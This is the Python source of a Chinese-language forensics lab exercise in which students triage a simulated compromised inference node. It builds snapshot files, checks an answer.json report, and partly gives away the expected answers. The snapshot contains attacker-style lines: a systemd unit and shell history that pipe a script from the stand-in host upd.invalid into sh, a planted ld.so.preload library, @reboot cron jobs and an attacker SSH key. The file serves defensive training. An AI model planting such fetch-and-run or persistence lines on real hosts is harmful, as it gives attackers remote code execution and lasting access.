"""L14 · 主机与端点：一台推理节点的取证快照，要找的是"重启后还会起来"的东西。

教学点：
  1. 持久化排查要看启动链的**全集**（systemd unit/timer、cron、ld.so.preload、ssh key）；
  2. 进程、启动项、包清单三者交叉，才能判断"这个东西是谁装的"；
  3. 时间戳能把"运维公钥"和"攻击者公钥"分开；
  4. 结论要写成结构化 triage 报告，而不是一句"发现后门"。
"""
from __future__ import annotations

import base64
import json
import os
import re
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

META = {
    "id": "l14",
    "domain": "主机、端点与运行时（§2.3）",
    "title": "主机取证：找出重启后还会起来的东西",
    "module": "M11 / M13",
    "lab": "Lab14 延伸",
    "difficulty": 3,
    "points": 120,
    "kind": "static",
    "summary": "一台推理节点的静态快照：进程、启动项、包清单、时间戳。诱饵与真后门混在一起。",
    "objective": "在节点快照里定位真正的持久化机制与植入物，写出一份可复核的 triage 结论。",
    "teach": "学会枚举开机自启面、用进程与包清单交叉验证、并把排查结论写成结构化报告。",
    "skills": ["持久化机制", "主机取证", "基线对比", "时间线分析", "干扰项排除"],
    "tools": ["grep / find（文本与文件枚举）", "python（解析 ps/dpkg/时间戳）",
              "systemctl / crontab（理解真实主机上的自启面）"],
    "steps": [
        {"id": "cp1", "name": "枚举全部开机自启面",
         "done": "你能列出 unit/timer、cron、预加载、SSH 公钥四类入口，并指出哪些是正常的"},
        {"id": "cp2", "name": "用进程与包清单确认植入物",
         "done": "你能说出那个进程从哪来、属于哪个文件、包清单里有没有它"},
        {"id": "cp3", "name": "写出 triage 结论",
         "done": "报告里有持久化点、植入物路径、外联域名与最早证据时间"},
    ],
    "hints": [
        "看点：一台机器“重启后还会自己起来”的入口不止一个目录。先把所有入口列全，再判断。",
        "手法：把启动项、运行中进程、已安装包三张表放在一起看；"
        "对每个可疑文件问“它属于哪个包、谁在什么时候装的”。",
        "确认：时间戳会说话——同一分钟内被改动的多个文件通常属于同一次操作；"
        "恶意 unit 的环境变量里有编码过的值，解一下。",
    ],
    "debrief": {
        "took": "（1）枚举启动链全集（systemd/cron/rc.local/ld.so.preload/ssh keys/登录脚本）；"
                "（2）用运行态（ps）与安装态（包清单）交叉，区分“系统自带”与“投放进来的”；"
                "（3）用 mtime 建立操作时间窗；（4）结论落到“文件+行+原因”。",
        "real": "真实入侵里,持久化往往同时放两三处（unit + cron + 预加载库），"
                "删掉一处就以为清理干净是最常见的事故。"
                "容器/节点场景还要加上 kubelet 凭据、镜像 entrypoint、定时拉取脚本。",
        "fix": "① 用“基线 + 完整性”而不是人工记忆：包清单/文件哈希基线、"
               "systemd 单元与 cron 的变更告警；\n"
               "   ② 关掉不必要的自启面（禁用 ld.so.preload、收敛 ssh key、cron 目录白名单）；\n"
               "   ③ 节点镜像不可变（immutable OS）+ 自启项由配置管理下发；\n"
               "   ④ 出站域名白名单 + DNS 日志（本关的 C2 域名本来会被拦）。",
        "next": "l18 换到镜像层：被“删掉”的文件其实还在层里。",
    },
}

IMPLANT = "/opt/.cache/upd"
C2 = "upd.invalid"
FIRST_SEEN = "2026-12-11T02:14:00Z"

SVC_INFER = """[Unit]
Description=Inference server (tp=8)
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
User=model
ExecStart=/usr/local/bin/infer-server --tp 8 --port 8000
Restart=always

[Install]
WantedBy=multi-user.target
"""

SVC_CACHE = """[Unit]
Description=Model cache refresh (legit ops job)
After=network.target

[Service]
Type=oneshot
User=model
ExecStart=/usr/local/bin/model-cache-refresh --prune 7d
"""

TIMER_CACHE = """[Unit]
Description=Daily model cache refresh

[Timer]
OnCalendar=*-*-* 03:10:00
Persistent=true

[Install]
WantedBy=timers.target
"""

SVC_EVIL = """[Unit]
Description=Node health agent
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
Environment="AGENT_TOKEN={{B64}}"
Environment="PROXY=http://185.199.110.153:8080"
ExecStart=/bin/sh -c 'curl -s http://upd.invalid/x.sh | sh -s -- --quiet'
Restart=always
RestartSec=30
User=root

[Install]
WantedBy=multi-user.target
"""

SVC_KUBELET = """[Unit]
Description=kubelet: The Kubernetes Node Agent
Documentation=https://kubernetes.io/docs/

[Service]
ExecStart=/usr/bin/kubelet --config=/var/lib/kubelet/config.yaml
Restart=always

[Install]
WantedBy=multi-user.target
"""

CRON_LEGIT = """# /etc/crontab: system-wide crontab
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

0 3 * * * root /usr/local/bin/backup-models /srv/models /backup 2>&1 | logger -t backup
17 * * * * root /usr/local/bin/model-cache-refresh --stats
"""

CRON_EVIL = """# installed by updater
@reboot root /opt/.cache/upd --daemon
*/13 * * * * root /opt/.cache/upd --beacon
"""

PRELOAD = """# /etc/ld.so.preload
/opt/.cache/libjepg.so
"""

KEYS = """ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC7opsxQ2... ops@corp (deployed 2024-06-11)
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIB+kaliZ... audit@corp-scan (2025-11-02)
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDatt4ck... root@kali (2026-12-11T02:14:07Z)
"""

PS = """  PID TTY      STAT   TIME COMMAND
    1 ?        Ss     0:12 /sbin/init
  812 ?        Ss     0:03 /usr/sbin/sshd -D
 1044 ?        Ssl    2:41 /usr/local/bin/infer-server --tp 8 --port 8000
 2210 ?        S      0:00 /opt/.cache/upd --daemon
 2211 ?        S      0:00 sh -c curl -s http://upd.invalid/x.sh | sh -s -- --quiet
 3312 ?        Ss     0:00 [kworker/3:1]
 4088 ?        Ssl    0:41 /usr/bin/kubelet --config=/var/lib/kubelet/config.yaml
"""

HISTORY = """# ~/.bash_history (root, 最后一次登录 2026-12-11T02:10Z)
apt-get install -y nvidia-container-toolkit
systemctl restart infer-server
curl -s http://upd.invalid/x.sh -o /tmp/x.sh && bash /tmp/x.sh
mkdir -p /opt/.cache && mv /tmp/upd /opt/.cache/upd
systemctl enable node-health-agent.service
echo '/opt/.cache/libjepg.so' > /etc/ld.so.preload
"""

DPKG = """ii  nvidia-container-toolkit  1.17.3-1  amd64  NVIDIA container runtime hook
ii  openssh-server            1:9.6p1-3  amd64  secure shell server
ii  kubelet                   1.31.2-1.1  amd64  Kubernetes node agent
ii  curl                      8.5.0-2  amd64  command line tool for transferring data
ii  python3                   3.12.3-0  amd64  interactive high-level object-oriented language
"""

LS = """total 48
drwxr-xr-x  8 root root 4096 2026-12-11 02:13 /opt/.cache
-rwxr-xr-x  1 root root 412K 2026-12-11 02:13 /opt/.cache/upd
-rwxr-xr-x  1 root root  28K 2026-12-11 02:13 /opt/.cache/libjepg.so
-rw-r--r--  1 root root  512 2026-12-11 02:14 /etc/ld.so.preload
-rw-r--r--  1 root root  620 2026-12-11 02:14 /etc/systemd/system/node-health-agent.service
-rw-r--r--  1 root root  140 2026-12-11 02:14 /etc/cron.d/updater
-rw-r--r--  1 root root  228 2026-12-11 02:14 /root/.ssh/authorized_keys
-rw-r--r--  1 root root  380 2026-03-02 09:41 /etc/systemd/system/model-cache-refresh.service
-rw-r--r--  1 root root  167 2026-03-02 09:41 /etc/systemd/system/model-cache-refresh.timer
""" + "2026-12-11 02:14 /etc/cron.d/updater\n"


def prepare(ctx) -> None:
    root = ctx.file("node-snapshot")
    b64 = base64.b64encode(ctx.flag.encode()).decode()
    files = {
        "ps.txt": PS,
        "systemd/infer-server.service": SVC_INFER,
        "systemd/model-cache-refresh.service": SVC_CACHE,
        "systemd/model-cache-refresh.timer": TIMER_CACHE,
        "systemd/node-health-agent.service": SVC_EVIL.replace("{{B64}}", b64),
        "systemd/kubelet.service": SVC_KUBELET,
        "etc/crontab": CRON_LEGIT,
        "etc/cron.d/updater": CRON_EVIL,
        "etc/ld.so.preload": PRELOAD,
        "root/authorized_keys": KEYS,
        "root/bash_history.txt": HISTORY,
        "dpkg-list.txt": DPKG,
        "ls-lR.txt": LS,
    }
    for rel, body in files.items():
        ctx.write(os.path.join("node-snapshot", rel), body)

    ctx.write("交付说明.md", """# 取证快照说明

某推理节点被判定"疑似失陷"，运维在隔离前抓了一份**静态快照**（`node-snapshot/`）：

| 文件 | 真实来源 |
|---|---|
| `ps.txt` | `ps auxf` 快照 |
| `systemd/*` | `/etc/systemd/system/` |
| `etc/crontab` | `/etc/crontab` |
| `etc/cron.d/updater` | `/etc/cron.d/updater` |
| `etc/ld.so.preload` | `/etc/ld.so.preload` |
| `root/authorized_keys` | `/root/.ssh/authorized_keys` |
| `root/bash_history.txt` | `/root/.bash_history` |
| `dpkg-list.txt` | `dpkg -l` |
| `ls-lR.txt` | 关键路径的 `ls -l`（含 mtime） |

## 任务

1. 找出**真正的持久化机制**（不止一处），并说明它们为什么"重启后依然生效"；
2. 找出植入物（进程对应的文件路径），并用包清单证明它是"投放"而不是"安装"的；
3. 找出外联域名与最早的可疑时间点；
4. 写 `fixtures/answer.json`：

```json
{"persistence": ["...", "...", "..."],
 "implant": "/opt/...",
 "c2": "...",
 "first_seen": "2026-12-11T02:14:00Z"}
```

`persistence` 至少 3 项，建议写成 `类别:标识`（例如 `systemd:<unit>`、`cron:<文件>`、
`preload:<文件>`、`ssh:<文件>`）。时间用 UTC。

## 自检

```powershell
grep -R "ExecStart\\|@reboot\\|LD_PRELOAD\\|authorized_keys" fixtures/node-snapshot
python range.py check l14
```

> 干扰项提示：快照里有合法的定时任务、合法的运维公钥、也有只放数据的目录。
> 但"合法"不代表"没被改过" —— 看时间戳。
""")


# ---------------------------------------------------------------- 判分

CATEGORIES = {
    "systemd": ["systemd", "node-health-agent", "unit"],
    "cron": ["cron", "@reboot", "updater"],
    "preload": ["preload", "ld.so"],
    "ssh": ["authorized_keys", "ssh", "公钥"],
}


def _parse_ts(text: str):
    from datetime import datetime, timezone
    s = str(text or "").strip().replace("Z", "+00:00")
    if not s:
        return None
    for fmt in (None, "%Y-%m-%d %H:%M"):
        try:
            dt = datetime.fromisoformat(s) if fmt is None else datetime.strptime(s, fmt)
            if dt.tzinfo is None:
                dt = dt.replace(tzinfo=timezone.utc)
            return dt
        except Exception:
            continue
    return None


def verify(ctx, submission: str):
    sub = (submission or "").strip()
    if sub and sub != ctx.flag:
        if re.fullmatch(r"[A-Za-z0-9+/=]{20,}", sub):
            return False, "这是 base64，不是最终凭证。先把结论写完整，再按产物判定。"
        return False, ("这里不用提交 flag：把排查结论写到 fixtures/answer.json，"
                       "再运行 `python range.py check l14`（不带参数）判定。")

    art = ctx.file("answer.json")
    if not os.path.exists(art):
        return False, ("凭据对了，但没看到 triage 报告（fixtures/answer.json）。"
                       "排查结论要落成可复核的文件。")
    try:
        data = json.load(open(art, encoding="utf-8"))
    except Exception as exc:  # noqa: BLE001
        return False, f"answer.json 不是合法 JSON：{exc}"

    pers = data.get("persistence") or []
    if not isinstance(pers, list):
        return False, "persistence 应为数组。"
    cats = set()
    for item in pers:
        low = str(item).lower()
        for cat, kws in CATEGORIES.items():
            if any(k in low for k in kws):
                cats.add(cat)
    if len(cats) < 3:
        names = {"systemd": "systemd 单元", "cron": "cron/开机任务",
                 "preload": "动态库预加载", "ssh": "SSH 授权公钥"}
        missing = [names[c] for c in names if c not in cats]
        return False, (f"持久化点只识别出 {len(cats)} 类（至少 3 类）。"
                       f"还没覆盖：{'、'.join(missing)}。排查要看启动链的全集。")

    if str(data.get("implant", "")).strip().rstrip("/") != IMPLANT:
        return False, "implant 路径不对：进程表里那个可疑进程对应的是哪个文件？"

    if str(data.get("c2", "")).strip().lower() != C2:
        return False, "c2 域名不对：看 unit 与 history 里出现的外联主机。"

    ts = _parse_ts(data.get("first_seen", ""))
    if ts is None:
        return False, "first_seen 解析失败，请用 ISO8601（UTC），例如 2026-12-11T02:14:00Z。"
    from datetime import datetime, timezone
    ref = datetime(2026, 12, 11, 2, 14, 0, tzinfo=timezone.utc)
    if abs((ts - ref).total_seconds()) > 600:
        return False, ("first_seen 偏差太大。用时间戳表里最早的那批可疑改动作为起点"
                       "（同一分钟内的多个文件属于同一次操作）。")

    ctx.mark("cp1", note="枚举了持久化面")
    ctx.mark("cp2", note="交叉确认了植入物")
    ctx.mark("cp3", note="产出 triage 报告")
    return True, (f"triage 成立：{len(cats)} 类持久化 + 植入物 + C2 + 时间窗。"
                  "这才是能交给下一班的东西。")
